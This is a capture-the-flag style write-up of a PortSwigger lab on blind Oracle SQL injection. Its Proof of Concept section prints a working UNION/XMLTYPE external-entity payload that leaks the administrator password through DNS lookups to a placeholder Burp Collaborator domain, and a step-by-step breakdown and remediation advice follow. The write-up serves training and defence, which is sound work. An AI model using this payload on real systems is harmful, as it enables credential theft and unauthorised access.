# Blind SQL Injection with Out-of-Band Data Exfiltration     

## Vulnerability Overview

**Vulnerability Type:** Blind SQL Injection (OOB Data Exfiltration)  
**Database:** Oracle  
**Platform:** PortSwigger Web Security Academy  
**Difficulty:** Practitioner  
**Status:** Solved

### Description

The application uses a `TrackingId` cookie for analytics and incorporates its value into a backend SQL query.

The query executes asynchronously and does not affect the application's HTTP response. Therefore, the result of an injected SQL query cannot be directly retrieved through the normal response.

The database supports out-of-band interactions with an external domain.

The database contains a `users` table with the following columns:

- `username`
- `password`

The objective was to retrieve the password of the `administrator` user and authenticate using the extracted credentials.

The vulnerability was exploited by combining Oracle SQL injection with XML external entity processing and DNS-based data exfiltration.

## Source & Sink Identification

### Source

The `TrackingId` cookie:

```http
Cookie: TrackingId=someRandomValue
```

The cookie value is incorporated into the backend SQL query.

### Sink

The backend SQL query executed by the Oracle database.

The injected expression reaches Oracle XML processing functions, which trigger an external entity resolution.

## Investigation & Detection Workflow

### 1. Identify the Injection Point

Inspect application requests and locate user-controlled inputs that may be incorporated into SQL queries.

In this lab, the relevant input was the `TrackingId` cookie.

Send the request to Burp Repeater for controlled testing.

### 2. Investigate the Blind SQL Injection Behavior

The lab description established that the query executes asynchronously and does not affect the HTTP response.

This means that traditional response-based techniques cannot directly reveal the query result.

In a real assessment, investigate the behavior using:

- SQL syntax tests
- Boolean condition comparisons
- Error behavior
- Timing behavior
- Database-specific fingerprints

If the query is confirmed or strongly suspected to be blind and asynchronous, consider OOB techniques.

### 3. Confirm OOB Capability

Use the OOB detection method from the previous lab.

Generate a unique Burp Collaborator domain and inject a database-specific payload that triggers an external lookup.

Observe the DNS or HTTP interaction.

This establishes that the database can initiate an external interaction through the injection point.

### 4. Move from Detection to Data Exfiltration

Once the OOB channel is confirmed, modify the payload so that the result of a SQL subquery is concatenated into the external domain.

The previous lab used a fixed Collaborator hostname.

This lab uses a dynamically constructed hostname containing the administrator's password.

Conceptually:

```text
<database-value>.<collaborator-domain>
```

The database resolves the resulting hostname, exposing the extracted value through the interaction details.

## Vulnerable Code Analysis

The lab does not provide the application's backend source code. The following is a conceptual representation:

```sql
SELECT ...
FROM ...
WHERE tracking_id = '<USER_INPUT>';
```

The application incorporates untrusted cookie data into SQL syntax without parameterization.

Because the query executes asynchronously, its result does not influence the HTTP response.

This creates a blind SQL injection vulnerability that can be exploited through an OOB channel.

## Proof of Concept (PoC)

### Injection Point

```http
TrackingId=INJECT_HERE
```

### Data Exfiltration Payload

```sql
' UNION SELECT EXTRACTVALUE(
    XMLTYPE(
        '<?xml version="1.0" encoding="UTF-8"?>
        <!DOCTYPE root [
          <!ENTITY % remote SYSTEM
          "http://'||(
            SELECT password
            FROM users
            WHERE username='administrator'
          )||'.BURP-COLLABORATOR-SUBDOMAIN/">
          %remote;
        ]>'
    ),
    '/l'
) FROM dual--
```

Replace `BURP-COLLABORATOR-SUBDOMAIN` with a unique Burp Collaborator domain.

The payload is Oracle-specific and may require URL encoding when inserted into the HTTP cookie.

### Verification

1. Send the modified request through Burp Repeater.
2. Open Burp Collaborator.
3. Click **Poll now**.
4. Inspect the DNS interaction.
5. Locate the full queried domain name.
6. Extract the value appearing before the Collaborator domain.
7. Use the extracted password to log in as `administrator`.

For DNS interactions, inspect the full domain name in the interaction details.

For HTTP interactions, inspect the Host header in the request received by Collaborator.

The administrator login succeeded, confirming that the extracted value was the correct password.

## Payload Breakdown

### 1. SQL Injection Layer

```sql
' UNION SELECT ... FROM dual--
```

Closes the original SQL string and appends an injected query.

### 2. Data Retrieval Layer

```sql
SELECT password
FROM users
WHERE username='administrator'
```

Retrieves the password associated with the administrator account.

### 3. String Concatenation Layer

```sql
'||(SELECT password FROM users WHERE username='administrator')||'
```

Oracle uses `||` for string concatenation.

The subquery result is inserted into the external resource URL.

### 4. XML External Entity Layer

```xml
<!DOCTYPE root [
  <!ENTITY % remote SYSTEM
  "http://EXTRACTED_VALUE.COLLABORATOR-DOMAIN/">
  %remote;
]>
```

The XML parser attempts to resolve the external parameter entity.

This causes the database server to perform an external lookup.

### 5. DNS Exfiltration Layer

The external hostname contains the extracted password:

```text
<EXTRACTED_PASSWORD>.<COLLABORATOR-DOMAIN>
```

The DNS interaction exposes the value through the full queried domain name.

## Attack Flow

1. Identified the `TrackingId` cookie as the SQL injection source.
2. Recognized that the backend query executes asynchronously.
3. Determined that normal response-based extraction was ineffective.
4. Identified Oracle-specific SQL and XML processing functions.
5. Generated a unique Burp Collaborator domain.
6. Confirmed the OOB interaction capability.
7. Modified the payload to retrieve the administrator password.
8. Concatenated the password into the external entity URL.
9. Sent the request and polled Collaborator.
10. Extracted the password from the DNS interaction.
11. Logged in as the administrator.
12. Confirmed the lab was solved.

## Impact

OOB SQL injection with data exfiltration can potentially allow an attacker to:

- Retrieve sensitive database values despite the absence of visible query results.
- Extract credentials or other confidential information.
- Bypass application-level response limitations.
- Use permitted outbound DNS or HTTP traffic as an exfiltration channel.

The severity depends on the exposed data, database privileges, and network controls.

## Remediation

- Use parameterized queries or prepared statements.
- Avoid concatenating user-controlled cookie values into SQL statements.
- Restrict outbound DNS and HTTP traffic from database servers.
- Disable or restrict unsafe XML external entity processing.
- Apply least-privilege permissions to database accounts.
- Monitor unexpected DNS queries and external connections originating from database infrastructure.

## Key Learning Points

- OOB SQL injection can be used for both vulnerability detection and data extraction.
- The first OOB lab established the external interaction channel.
- The second lab reused the same channel to exfiltrate a database value.
- Oracle uses `||` for string concatenation.
- A SQL subquery can be embedded into an external hostname.
- DNS interaction details can reveal data encoded in the queried domain.
- Successful authentication using the extracted password provides additional confirmation of the exfiltration result.
- OOB techniques are particularly useful when SQL queries execute asynchronously and provide no visible response.
